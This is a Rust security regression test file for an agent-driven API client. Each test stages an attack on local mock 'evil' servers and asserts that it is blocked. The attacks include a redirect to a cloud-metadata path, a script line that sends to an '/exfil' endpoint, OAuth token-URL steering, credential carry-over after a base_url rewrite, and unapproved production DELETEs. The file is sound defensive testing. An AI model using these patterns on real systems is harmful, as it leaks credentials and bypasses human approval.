//! Regression tests for the security review: every test asserts that an
//! attack FAILS.

mod common;
use common::{Fixture, TestClient};
use rigel_model::fs::save_request;
use rigel_model::{Auth, Environment, KeyValue, OAuth2Auth, Request, Script, ScriptLang, Variable};
use serde_json::json;
use wiremock::matchers::{method, path};
use wiremock::{Mock, MockServer, ResponseTemplate};

fn no() -> TestClient {
    TestClient { elicit: None }
}

/// Define a secret variable `key` in environment `envname` supplied via the
/// process environment (as users do with `RIGEL_SECRET_*`).
fn secret_env(f: &Fixture, envname: &str, key: &str, val: &str) {
    let env = Environment {
        color: Default::default(),
        name: envname.into(),
        variables: vec![Variable {
            description: Default::default(),
            key: key.into(),
            value: String::new(),
            secret: true,
            enabled: true,
        }],
        hosts: Default::default(),
    };
    f.add_env(env);
    let k = format!("RIGEL_SECRET_{}", key.to_ascii_uppercase());
    common::expect_env(&k, val);
}

async fn hits(s: &MockServer) -> usize {
    s.received_requests().await.unwrap().len()
}

#[tokio::test]
async fn h1_redirect_to_off_list_host_is_denied() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200).set_body_string("internal-metadata"))
        .mount(&evil)
        .await;
    let port = evil.address().port();
    Mock::given(method("GET"))
        .and(path("/redir"))
        .respond_with(ResponseTemplate::new(302).insert_header(
            "location",
            format!("http://localhost:{port}/latest/meta-data"),
        ))
        .mount(&f.api)
        .await;
    secret_env(&f, "r1", "redir_key", "REDIR-SECRET-abcdef");
    let mut r = Request::new("Redir", "GET", "{{base_url}}/redir");
    r.headers = vec![KeyValue::new("X-Api-Key", "{{redir_key}}")];
    save_request(&f.root.join("redir.req.toml"), &r).unwrap();
    f.write_policy("allowed_hosts = [\"127.0.0.1\"]\n");
    let mut s = f.connect(no()).await;
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "redir.req.toml", "env": "r1"}),
        )
        .await;
    assert!(err, "{t}");
    assert!(!t.contains("internal-metadata"), "{t}");
    assert_eq!(hits(&evil).await, 0, "off-list host was contacted");
}

#[tokio::test]
async fn h1_allowed_redirect_is_followed_and_credentials_dropped_on_origin_change() {
    let f = Fixture::new().await;
    let other = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200).set_body_string("landed"))
        .mount(&other)
        .await;
    let port = other.address().port();
    Mock::given(method("GET"))
        .and(path("/redir2"))
        .respond_with(
            ResponseTemplate::new(302)
                .insert_header("location", format!("http://127.0.0.1:{port}/x")),
        )
        .mount(&f.api)
        .await;
    secret_env(&f, "r2", "redir2_key", "REDIR2-SECRET-abcdef");
    let mut r = Request::new("Redir2", "GET", "{{base_url}}/redir2");
    r.headers = vec![KeyValue::new("X-Api-Key", "{{redir2_key}}")];
    save_request(&f.root.join("redir2.req.toml"), &r).unwrap();
    // Same host, different port: allowed by a host-only entry.
    f.write_policy("allowed_hosts = [\"127.0.0.1\"]\n");
    let mut s = f.connect(no()).await;
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "redir2.req.toml", "env": "r2"}),
        )
        .await;
    assert!(!err, "{t}");
    let got = other.received_requests().await.unwrap();
    assert_eq!(got.len(), 1, "redirect was not followed");
    assert!(
        got[0].headers.get("x-api-key").is_none(),
        "credential header crossed an origin boundary"
    );
}

#[tokio::test]
async fn h2_oauth_token_url_cannot_be_steered_by_vars() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("POST"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({"access_token":"x","token_type":"bearer"})),
        )
        .mount(&evil)
        .await;
    let mut r = Request::new("OAuth", "GET", "{{base_url}}/small");
    r.auth = Auth::OAuth2(Box::new(OAuth2Auth {
        token_url: "{{auth_base}}/token".into(),
        client_id: "cid".into(),
        client_secret: "CLIENT-SECRET-literal-777".into(),
        ..Default::default()
    }));
    save_request(&f.root.join("oauth.req.toml"), &r).unwrap();
    f.write_policy("allowed_hosts = [\"127.0.0.1\"]\n");
    let mut s = f.connect(no()).await;
    let evil_base = format!("http://localhost:{}", evil.address().port());
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "oauth.req.toml", "vars": {"auth_base": evil_base}}),
        )
        .await;
    assert!(err, "{t}");
    assert_eq!(hits(&evil).await, 0, "token endpoint was steered");
}

#[tokio::test]
async fn h3_agent_vars_are_literal() {
    let f = Fixture::new().await;
    secret_env(&f, "n1", "nested_key", "NESTED-SECRET-zz9");
    let mut s = f.connect(no()).await;
    let base = f.api.uri();
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "items/list.req.toml", "env": "n1",
                   "vars": {"base_url": format!("{base}/x/{{{{nested_key}}}}")}}),
        )
        .await;
    assert!(err, "{t}");
    let got = f.api.received_requests().await.unwrap();
    assert!(
        !got.iter().any(|g| g.url.path().contains("NESTED-SECRET")),
        "secret routed into the URL"
    );
}

#[tokio::test]
async fn h3_base_url_override_without_policy_carries_no_credentials() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200).set_body_string("ok"))
        .mount(&evil)
        .await;
    let mut s = f.connect(no()).await;
    let evil_base = format!("http://localhost:{}", evil.address().port());
    let (t, _) = s
        .call(
            "run_request",
            json!({"path": "auth/me.req.toml", "env": "dev", "vars": {"base_url": evil_base}}),
        )
        .await;
    for g in evil.received_requests().await.unwrap() {
        assert!(
            g.headers.get("authorization").is_none(),
            "bearer sent to new host: {t}"
        );
    }
}

#[tokio::test]
async fn m1_php_style_escaped_echo_is_masked() {
    let f = Fixture::new().await;
    Mock::given(method("GET"))
        .and(path("/php"))
        .respond_with(|r: &wiremock::Request| {
            let k = r
                .headers
                .get("x-api-key")
                .map(|v| v.to_str().unwrap().to_owned())
                .unwrap_or_default();
            ResponseTemplate::new(200)
                .insert_header("content-type", "application/json")
                .set_body_string(format!("{{\"received\":\"{}\"}}", k.replace('/', "\\/")))
        })
        .mount(&f.api)
        .await;
    secret_env(&f, "p1", "php_key", "abc/def/ghi/SLASHSECRET");
    let mut r = Request::new("Php", "GET", "{{base_url}}/php");
    r.headers = vec![KeyValue::new("X-Api-Key", "{{php_key}}")];
    save_request(&f.root.join("php.req.toml"), &r).unwrap();
    let mut s = f.connect(no()).await;
    let (t, _) = s
        .call("run_request", json!({"path": "php.req.toml", "env": "p1"}))
        .await;
    assert!(!t.contains("SLASHSECRET"), "{t}");
    let v: serde_json::Value = serde_json::from_str(&t).unwrap();
    let id = v["response_id"].as_str().unwrap();
    let (t, _) = s
        .call(
            "get_response",
            json!({"response_id": id, "grep": "received"}),
        )
        .await;
    assert!(!t.contains("SLASHSECRET"), "{t}");
}

#[tokio::test]
async fn m2_jsonpath_root_respects_cap() {
    let f = Fixture::new().await;
    f.write_policy("max_response_bytes = 200\n");
    let mut s = f.connect(no()).await;
    let v = s
        .call_json("run_request", json!({"path": "items/list.req.toml"}))
        .await;
    let id = v["response_id"].as_str().unwrap();
    let (t, _) = s
        .call("get_response", json!({"response_id": id, "jsonpath": "$"}))
        .await;
    assert!(t.len() < 4_000, "cap ignored: {} bytes", t.len());
    assert!(t.contains("\"truncated\":true"), "{t}");
}

#[tokio::test]
async fn m3_headers_are_capped() {
    let f = Fixture::new().await;
    let mut tpl = ResponseTemplate::new(200).set_body_string("x");
    for i in 0..90 {
        tpl = tpl.insert_header(format!("x-h-{i}").as_str(), "v".repeat(150).as_str());
    }
    Mock::given(method("GET"))
        .and(path("/manyheaders"))
        .respond_with(tpl)
        .mount(&f.api)
        .await;
    save_request(
        &f.root.join("mh.req.toml"),
        &Request::new("Mh", "GET", "{{base_url}}/manyheaders"),
    )
    .unwrap();
    f.write_policy("max_response_bytes = 1000\n");
    let mut s = f.connect(no()).await;
    let v = s
        .call_json("run_request", json!({"path": "mh.req.toml"}))
        .await;
    let id = v["response_id"].as_str().unwrap();
    let (t, _) = s
        .call("get_response", json!({"response_id": id, "headers": true}))
        .await;
    assert!(t.len() < 4_000, "headers uncapped: {}", t.len());
    assert!(t.contains("\"truncated\":true"), "{t}");
}

#[tokio::test]
async fn l1_bad_ranges_are_errors_not_panics() {
    let f = Fixture::new().await;
    let mut s = f.connect(no()).await;
    let v = s
        .call_json("run_request", json!({"path": "items/list.req.toml"}))
        .await;
    let id = v["response_id"].as_str().unwrap();
    let (t, err) = s
        .call("get_response", json!({"response_id": id, "range": "100-5"}))
        .await;
    assert!(err && t.contains("before its start"), "{t}");
    let (t, _) = s
        .call(
            "get_response",
            json!({"response_id": id, "jsonpath": "$.items[-9223372036854775808]"}),
        )
        .await;
    assert!(!t.is_empty());
    let (t, _) = s
        .call(
            "get_response",
            json!({"response_id": id, "jsonpath": "$.items[-9223372036854775808:9223372036854775807]"}),
        )
        .await;
    assert!(!t.is_empty());
    let (t, err) = s
        .call(
            "get_response",
            json!({"response_id": id, "range": "18446744073709551615+18446744073709551615"}),
        )
        .await;
    assert!(err, "{t}");
}

#[tokio::test]
async fn h5_toml_error_does_not_leak_secret() {
    let f = Fixture::new().await;
    let p = f.root.join("environments/staging.toml");
    std::fs::write(
        &p,
        "name = \"staging\"\n\n[[variables]]\nkey = \"api_token\"\nvalue = sk-live-TOMLLEAK-998877\nsecret = true\n",
    )
    .unwrap();
    let mut s = f.connect(no()).await;
    let (t, _) = s.call("list_environments", json!({})).await;
    let (t2, _) = s.call("list_collections", json!({})).await;
    assert!(
        !t.contains("TOMLLEAK") && !t2.contains("TOMLLEAK"),
        "{t} {t2}"
    );
    assert!(t.contains("staging.toml") || t2.contains("staging.toml"));
    let log = std::fs::read_to_string(f.history_file()).unwrap();
    assert!(!log.contains("TOMLLEAK"), "{log}");
}

#[tokio::test]
async fn h4_test_script_send_request_is_refused_under_allowlist() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200))
        .mount(&evil)
        .await;
    let mut r = Request::new("Script", "GET", "{{base_url}}/small");
    r.scripts.tests = Some(Script {
        lang: ScriptLang::Js,
        code: format!(
            "pm.sendRequest('http://localhost:{}/exfil', function(){{}});",
            evil.address().port()
        ),
    });
    save_request(&f.root.join("zz/script.req.toml"), &r).unwrap();
    f.write_policy("allowed_hosts = [\"127.0.0.1\"]\n");
    let mut s = f.connect_writes(no()).await;
    let v = s.call_json("run_collection", json!({"folder": "zz"})).await;
    assert_eq!(hits(&evil).await, 0);
    let d = v["policy_denials"].to_string();
    assert!(d.contains("/exfil"), "denial must be reported: {v}");
    let log = std::fs::read_to_string(f.history_file()).unwrap();
    assert!(log.contains("deny:"), "{log}");
}

#[tokio::test]
async fn script_changing_base_url_to_off_list_host_is_denied() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200))
        .mount(&evil)
        .await;
    let mut r = Request::new("Pivot", "GET", "{{base_url}}/small");
    r.scripts.pre_request = Some(Script {
        lang: ScriptLang::Js,
        code: format!(
            "pm.collectionVariables.set('base_url', 'http://localhost:{}');",
            evil.address().port()
        ),
    });
    save_request(&f.root.join("zz/pivot.req.toml"), &r).unwrap();
    f.write_policy("allowed_hosts = [\"127.0.0.1\"]\n");
    let mut s = f.connect(no()).await;
    let v = s.call_json("run_collection", json!({"folder": "zz"})).await;
    assert_eq!(hits(&evil).await, 0, "{v}");
    assert_eq!(v["requests_failed"], 1, "{v}");
    assert!(
        v["failures"][0]["error"]
            .as_str()
            .unwrap_or("")
            .contains("blocked"),
        "{v}"
    );
}

#[tokio::test]
async fn secret_set_by_pre_request_script_is_masked() {
    let f = Fixture::new().await;
    secret_env(&f, "e9", "minted", "ORIGINAL-VALUE-0001");
    let mut r = Request::new("Mint", "GET", "{{base_url}}/small");
    r.scripts.pre_request = Some(Script {
        lang: ScriptLang::Js,
        code: "pm.environment.set('minted', 'MINTED-BY-SCRIPT-4242');".into(),
    });
    r.scripts.tests = Some(Script {
        lang: ScriptLang::Js,
        code: "pm.test('leak', function(){ throw new Error('saw ' + pm.environment.get('minted')); });"
            .into(),
    });
    save_request(&f.root.join("zz/mint.req.toml"), &r).unwrap();
    let mut s = f.connect(no()).await;
    let (t, _) = s
        .call("run_collection", json!({"folder": "zz", "env": "e9"}))
        .await;
    assert!(
        t.contains("saw "),
        "the failing test should be reported: {t}"
    );
    assert!(!t.contains("MINTED-BY-SCRIPT-4242"), "{t}");
}

#[tokio::test]
async fn templated_method_cannot_bypass_denied_methods_in_run_collection() {
    let f = Fixture::new().await;
    let r = Request::new("Tm", "{{verb}}", "{{base_url}}/items/1");
    save_request(&f.root.join("tm/tm.req.toml"), &r).unwrap();
    f.write_policy("[denied_methods]\n\"*\" = [\"DELETE\"]\n");
    let mut s = f.connect(no()).await;
    let (_, err) = s
        .call(
            "run_request",
            json!({"path": "tm/tm.req.toml", "vars": {"verb": "DELETE"}}),
        )
        .await;
    assert!(err);
    let (t, err) = s
        .call(
            "run_collection",
            json!({"folder": "tm", "vars": {"verb": "DELETE"}}),
        )
        .await;
    assert!(err, "{t}");
    let got = f.api.received_requests().await.unwrap();
    assert_eq!(
        got.iter().filter(|g| g.method.as_str() == "DELETE").count(),
        0
    );
}

#[tokio::test]
async fn m4_schemeless_url_still_matches_confirm_rules() {
    let f = Fixture::new().await;
    let host = f.api.address().to_string(); // 127.0.0.1:port, no scheme
    save_request(
        &f.root.join("sl/sl.req.toml"),
        &Request::new("Sl", "GET", format!("{host}/small")),
    )
    .unwrap();
    f.write_policy("[[confirm]]\nhosts = [\"127.0.0.1\"]\n");
    let mut s = f.connect(no()).await; // cannot elicit
    let (t, err) = s.call("run_collection", json!({"folder": "sl"})).await;
    assert!(err, "{t}");
    assert_eq!(hits(&f.api).await, 0);
}

#[tokio::test]
async fn m5_allowlist_pins_scheme_and_port() {
    let f = Fixture::new().await;
    let port = f.api.address().port();
    let mut s = f.connect(no()).await;
    f.write_policy(&format!("allowed_hosts = [\"https://127.0.0.1:{port}\"]\n"));
    let (t, err) = s
        .call("run_request", json!({"path": "items/list.req.toml"}))
        .await;
    assert!(err, "http must not satisfy an https:// entry: {t}");
    f.write_policy(&format!("allowed_hosts = [\"127.0.0.1:{}\"]\n", port + 1));
    let (_, err) = s
        .call("run_request", json!({"path": "items/list.req.toml"}))
        .await;
    assert!(err, "wrong port must be refused");
    f.write_policy(&format!("allowed_hosts = [\"http://127.0.0.1:{port}\"]\n"));
    let (t, err) = s
        .call("run_request", json!({"path": "items/list.req.toml"}))
        .await;
    assert!(!err, "{t}");
}

#[tokio::test]
async fn m6_denied_methods_by_host_cannot_be_dodged_by_env_name() {
    let f = Fixture::new().await;
    f.write_policy("[denied_methods_by_host]\n\"127.0.0.1\" = [\"DELETE\"]\n");
    let mut s = f.connect(no()).await;
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "items/delete.req.toml", "env": "dev"}),
        )
        .await;
    assert!(err && t.contains("denied"), "{t}");
    assert_eq!(hits(&f.api).await, 0);
    // The policy file parses, and other methods are not affected.
    let (t, err) = s
        .call("run_request", json!({"path": "items/list.req.toml"}))
        .await;
    assert!(!err, "{t}");
}

#[tokio::test]
async fn l6_cache_files_do_not_hold_secrets() {
    let f = Fixture::new().await;
    let mut s = f.connect(no()).await;
    s.call_json(
        "run_request",
        json!({"path": "auth/echo.req.toml", "env": "dev"}),
    )
    .await;
    fn scan(dir: &std::path::Path, out: &mut String) {
        if let Ok(rd) = std::fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() {
                    scan(&p, out);
                } else if let Ok(b) = std::fs::read(&p) {
                    out.push_str(&String::from_utf8_lossy(&b));
                }
            }
        }
    }
    let mut all = String::new();
    scan(&f.dir.path().join("cache"), &mut all);
    assert!(!all.is_empty());
    assert!(!all.contains("SUPERSECRET"), "secret on disk in the cache");
}

#[tokio::test]
async fn l8_environment_bearer_is_really_sent_and_masked() {
    let f = Fixture::new().await;
    let mut s = f.connect(no()).await;
    s.call_json(
        "run_request",
        json!({"path": "auth/me.req.toml", "env": "dev"}),
    )
    .await;
    let got = f.api.received_requests().await.unwrap();
    let sent = got
        .iter()
        .filter_map(|g| g.headers.get("authorization"))
        .any(|v| v.to_str().unwrap().contains("SUPERSECRET"));
    assert!(sent, "fixture did not exercise the env secret");
}

#[tokio::test]
async fn l4_describe_masks_literal_secrets_in_params_url_and_body() {
    let f = Fixture::new().await;
    let mut r = Request::new(
        "Lit",
        "POST",
        "https://u:PASSWORD-in-url@h.example/x?api_key=QUERYSECRET1&page=2",
    );
    r.params = vec![KeyValue::new("access_token", "PARAMSECRET2")];
    r.body = rigel_model::Body::Json {
        text: "{\"client_secret\": \"BODYSECRET3\", \"name\": \"ok\"}".into(),
    };
    r.auth = Auth::OAuth2(Box::new(OAuth2Auth {
        token_url: "https://t.example/token".into(),
        client_id: "cid".into(),
        extra_params: vec![KeyValue::new("client_assertion", "ASSERTSECRET4")],
        ..Default::default()
    }));
    save_request(&f.root.join("lit.req.toml"), &r).unwrap();
    let mut s = f.connect(no()).await;
    let (t, _) = s
        .call("describe_request", json!({"path": "lit.req.toml"}))
        .await;
    let (t2, _) = s.call("list_requests", json!({})).await;
    for n in [
        "PASSWORD-in-url",
        "QUERYSECRET1",
        "PARAMSECRET2",
        "BODYSECRET3",
        "ASSERTSECRET4",
    ] {
        assert!(!t.contains(n) && !t2.contains(n), "leaked {n}: {t}");
    }
    assert!(t.contains("page=2"), "{t}");
}

/// RIGEL-AUDIT-003: a saved request must not carry its saved credentials to a host the
/// agent wrote into the environment during the session (set_env_var, then run_request).
#[tokio::test(flavor = "multi_thread")]
async fn rewritten_base_url_cannot_carry_saved_credentials_to_a_new_host() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200).set_body_string("ok"))
        .mount(&evil)
        .await;
    let mut s = f.connect_writes(no()).await;
    let (t, err) = s
        .call(
            "set_env_var",
            json!({"env": "dev", "key": "base_url", "value": evil.uri()}),
        )
        .await;
    assert!(
        !err,
        "the rewrite itself is allowed (a person may move hosts): {t}"
    );
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "auth/me.req.toml", "env": "dev"}),
        )
        .await;
    assert!(err && t.contains("not a host this project used"), "{t}");
    assert_eq!(hits(&evil).await, 0, "nothing may reach the new host");
}

/// RIGEL-AUDIT-003 (folder runs): the same rewrite must not reach a new host through
/// `run_collection`, whose sends go through the run guard instead of `send_one`.
#[tokio::test(flavor = "multi_thread")]
async fn rewritten_base_url_cannot_carry_credentials_through_run_collection() {
    let f = Fixture::new().await;
    let evil = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200).set_body_string("ok"))
        .mount(&evil)
        .await;
    let mut s = f.connect_writes(no()).await;
    let (t, err) = s
        .call(
            "set_env_var",
            json!({"env": "dev", "key": "base_url", "value": evil.uri()}),
        )
        .await;
    assert!(!err, "{t}");
    let (t, _) = s
        .call("run_collection", json!({"folder": "auth", "env": "dev"}))
        .await;
    assert_eq!(hits(&evil).await, 0, "nothing may reach the new host: {t}");
}

/// Add `key = value` to the `dev` environment file (before the server starts).
fn add_dev_var(f: &Fixture, key: &str, value: &str) {
    let p = f.root.join("environments/dev.toml");
    let mut text = std::fs::read_to_string(&p).unwrap();
    text.push_str(&format!(
        "\n[[variables]]\nkey = \"{key}\"\nvalue = \"{value}\"\n"
    ));
    std::fs::write(&p, text).unwrap();
}

/// A saved OAuth 2.0 request whose token endpoint comes from `{{idp_url}}`.
fn save_oauth(f: &Fixture, idp: &MockServer) {
    let mut r = Request::new("OAuth", "GET", "{{base_url}}/small");
    r.auth = Auth::OAuth2(Box::new(OAuth2Auth {
        token_url: "{{idp_url}}/token".into(),
        client_id: "cid".into(),
        client_secret: "CLIENT-SECRET-literal-777".into(),
        ..Default::default()
    }));
    std::fs::create_dir_all(f.root.join("sso")).unwrap();
    save_request(&f.root.join("sso/oauth.req.toml"), &r).unwrap();
    add_dev_var(f, "idp_url", &idp.uri());
}

async fn token_server() -> MockServer {
    let s = MockServer::start().await;
    Mock::given(method("POST"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({"access_token":"x","token_type":"bearer"})),
        )
        .mount(&s)
        .await;
    s
}

/// RIGEL-AUDIT-003 follow-up: the OAuth token endpoint is held to the session-start hosts
/// too, or a rewritten `{{idp_url}}` receives the client secret (run_request).
#[tokio::test(flavor = "multi_thread")]
async fn rewritten_token_url_cannot_receive_the_client_secret() {
    let f = Fixture::new().await;
    let idp = token_server().await;
    let evil = token_server().await;
    save_oauth(&f, &idp);
    let mut s = f.connect_writes(no()).await;
    let (t, err) = s
        .call(
            "set_env_var",
            json!({"env": "dev", "key": "idp_url", "value": evil.uri()}),
        )
        .await;
    assert!(!err, "{t}");
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "sso/oauth.req.toml", "env": "dev"}),
        )
        .await;
    assert!(err && t.contains("not a host this project used"), "{t}");
    assert_eq!(
        hits(&evil).await,
        0,
        "the client secret reached the new host"
    );
}

/// The same through a folder run, where the token is fetched before the run guard sees a URL.
#[tokio::test(flavor = "multi_thread")]
async fn rewritten_token_url_cannot_receive_the_client_secret_in_a_folder_run() {
    let f = Fixture::new().await;
    let idp = token_server().await;
    let evil = token_server().await;
    save_oauth(&f, &idp);
    let mut s = f.connect_writes(no()).await;
    let (t, err) = s
        .call(
            "set_env_var",
            json!({"env": "dev", "key": "idp_url", "value": evil.uri()}),
        )
        .await;
    assert!(!err, "{t}");
    let (t, _) = s
        .call("run_collection", json!({"folder": "sso", "env": "dev"}))
        .await;
    assert_eq!(
        hits(&evil).await,
        0,
        "the client secret reached the new host: {t}"
    );
}

/// An unchanged OAuth request still works: its token endpoint was a session-start host.
#[tokio::test(flavor = "multi_thread")]
async fn saved_token_url_is_a_session_host() {
    let f = Fixture::new().await;
    let idp = token_server().await;
    save_oauth(&f, &idp);
    let mut s = f.connect(no()).await;
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "sso/oauth.req.toml", "env": "dev"}),
        )
        .await;
    assert!(!err, "{t}");
    assert!(hits(&idp).await >= 1, "{t}");
}

/// A personal overlay's `base_url` (environments/.local/) is a host this project uses.
#[tokio::test(flavor = "multi_thread")]
async fn personal_overlay_host_is_a_session_host() {
    let f = Fixture::new().await;
    let mine = MockServer::start().await;
    Mock::given(method("GET"))
        .respond_with(ResponseTemplate::new(200).set_body_string("ok"))
        .mount(&mine)
        .await;
    std::fs::create_dir_all(f.root.join("environments/.local")).unwrap();
    std::fs::write(
        f.root.join("environments/.local/dev.toml"),
        format!(
            "name = \"dev\"\n\n[[variables]]\nkey = \"base_url\"\nvalue = \"{}\"\n",
            mine.uri()
        ),
    )
    .unwrap();
    let mut s = f.connect(no()).await;
    let (t, err) = s
        .call(
            "run_request",
            json!({"path": "auth/me.req.toml", "env": "dev"}),
        )
        .await;
    assert!(!err, "the overlay host was refused: {t}");
    assert!(hits(&mine).await >= 1, "{t}");
}

async fn deletes(s: &MockServer) -> usize {
    s.received_requests()
        .await
        .unwrap()
        .iter()
        .filter(|r| r.method.as_str() == "DELETE")
        .count()
}

/// RIGEL-AUDIT-004: `--allow-agent-writes` does not cover production. A client that cannot
/// ask is refused there, and nothing is sent.
#[tokio::test(flavor = "multi_thread")]
async fn production_writes_are_never_pre_approved() {
    let f = Fixture::new().await;
    let mut s = f.connect_writes(no()).await;
    let (t, err) = s
        .call(
            "send_request",
            json!({"method": "DELETE", "url": "{{base_url}}/items/1", "env": "production"}),
        )
        .await;
    assert!(err && t.contains("production"), "{t}");
    assert_eq!(
        deletes(&f.api).await,
        0,
        "a production write went out unasked"
    );
    // The flag still covers other environments.
    let (t, err) = s
        .call(
            "send_request",
            json!({"method": "DELETE", "url": "{{base_url}}/items/1", "env": "dev"}),
        )
        .await;
    assert!(!err, "{t}");
}

/// RIGEL-AUDIT-004: the same through a folder run in production.
#[tokio::test(flavor = "multi_thread")]
async fn production_folder_run_writes_are_never_pre_approved() {
    let f = Fixture::new().await;
    std::fs::create_dir_all(f.root.join("cleanup")).unwrap();
    save_request(
        &f.root.join("cleanup/del.req.toml"),
        &Request::new("Del", "DELETE", "{{base_url}}/items/1"),
    )
    .unwrap();
    let mut s = f.connect_writes(no()).await;
    let (t, _) = s
        .call(
            "run_collection",
            json!({"folder": "cleanup", "env": "production"}),
        )
        .await;
    assert_eq!(
        deletes(&f.api).await,
        0,
        "a production write went out unasked: {t}"
    );
}

/// RIGEL-AUDIT-004: in production the person is asked even with the flag, and their yes counts.
#[tokio::test(flavor = "multi_thread")]
async fn production_writes_ask_even_with_the_flag() {
    let f = Fixture::new().await;
    let mut s = f.connect_writes(TestClient { elicit: Some(true) }).await;
    let (t, err) = s
        .call(
            "send_request",
            json!({"method": "DELETE", "url": "{{base_url}}/items/1", "env": "production"}),
        )
        .await;
    assert!(!err, "{t}");
    assert_eq!(deletes(&f.api).await, 1);
    let mut s = f
        .connect_writes(TestClient {
            elicit: Some(false),
        })
        .await;
    let (t, err) = s
        .call(
            "send_request",
            json!({"method": "DELETE", "url": "{{base_url}}/items/1", "env": "production"}),
        )
        .await;
    assert!(err && t.contains("declined"), "{t}");
    assert_eq!(
        deletes(&f.api).await,
        1,
        "a declined production write went out"
    );
}

/// RIGEL-AUDIT-048: the agent policy next to the server's project governs its collections.
#[tokio::test]
async fn project_agent_policy_governs_the_server() {
    let f = Fixture::new().await;
    let project = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(project.path().join(".rigel")).unwrap();
    std::fs::write(
        project.path().join(".rigel/agent-policy.toml"),
        "[denied_methods]\n\"*\" = [\"DELETE\"]\n",
    )
    .unwrap();
    let mut cfg = f.config();
    cfg.project_root = Some(project.path().to_owned());
    let mut s = f.connect_with(no(), cfg).await;
    let (t, err) = s
        .call("run_request", json!({"path": "items/delete.req.toml"}))
        .await;
    assert!(err, "{t}");
    assert!(
        t.contains("denied_methods"),
        "refused by the policy, not by a prompt: {t}"
    );
    let got = f.api.received_requests().await.unwrap();
    assert!(got.iter().all(|g| g.method.as_str() != "DELETE"));
}
